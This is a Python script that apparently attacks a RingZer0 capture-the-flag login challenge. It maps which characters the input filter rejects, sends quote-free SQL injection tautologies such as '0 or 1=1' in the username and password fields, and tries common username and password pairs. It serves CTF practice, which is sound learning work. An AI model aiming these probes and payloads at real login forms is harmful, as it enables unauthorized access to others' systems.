#!/usr/bin/env python3
import itertools
import re
import string
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10052/"


def post(username, password):
    data = urllib.parse.urlencode({"username": username, "password": password}).encode()
    req = urllib.request.Request(BASE, data=data, headers={"User-Agent": "codex-ringzer0-filter-map/1.0"})
    with urllib.request.urlopen(req, timeout=10) as resp:
        html = resp.read().decode("utf-8", "replace")
    text = re.sub(r"(?is)<script.*?</script>|<style.*?</style>", " ", html)
    text = re.sub(r"(?s)<[^>]+>", " ", text)
    text = re.sub(r"\s+", " ", text).strip()
    flags = re.findall(r"FLAG-[A-Za-z0-9_{}\\-]+|FLAG\\{[^}]+\\}", html)
    if "Illegal characters" in text:
        state = "illegal"
    elif "Wrong username" in text:
        state = "wrong"
    elif flags:
        state = "flag"
    else:
        state = "other"
    return state, text[:700], flags, len(html)


def main():
    print("Single-character filter map in username field:")
    chars = string.ascii_letters + string.digits + " _-@./\\'\"`(),;#*=<>!|&+:%\t\n"
    for ch in chars:
        state, _, _, _ = post(f"a{ch}b", "x")
        if state == "illegal":
            printable = ch.encode("unicode_escape").decode()
            print(f"  illegal: {printable}")

    print("\nBaseline named users:")
    for user in ["admin", "noemie", "Noemie", "noemie_admin", "user", "test", "guest", "root"]:
        state, text, flags, size = post(user, "x")
        print(f"  user={user!r} -> {state} size={size} flags={flags} text={text}")

    print("\nQuote-free predicate probes:")
    payloads = [
        ("username", "admin", "0 or 1=1"),
        ("username", "admin", "0/**/or/**/1=1"),
        ("username", "admin", "0)or(1=1"),
        ("username", "admin", "0||1"),
        ("username", "admin", "0 or true"),
        ("username", "admin", "0 OR 1 LIKE 1"),
        ("password", "0 or 1=1", "x"),
        ("password", "0/**/or/**/1=1", "x"),
        ("password", "0)or(1=1", "x"),
        ("password", "0||1", "x"),
        ("password", "0 or true", "x"),
    ]
    for target, value, other in payloads:
        if target == "password":
            user, pw = other, value
        else:
            user, pw = value, other
        state, text, flags, size = post(user, pw)
        print(f"  {target}={value!r} other={other!r} -> {state} size={size} flags={flags} text={text}")

    print("\nKnown-user/password combos:")
    users = ["noemie", "Noemie", "guest", "user", "test", "admin"]
    pws = ["noemie", "password", "123456", "admin", "guest", "test", ""]
    for user, pw in itertools.product(users, pws):
        state, text, flags, size = post(user, pw)
        if state != "wrong":
            print(f"  {user!r}:{pw!r} -> {state} size={size} flags={flags} text={text}")


if __name__ == "__main__":
    main()
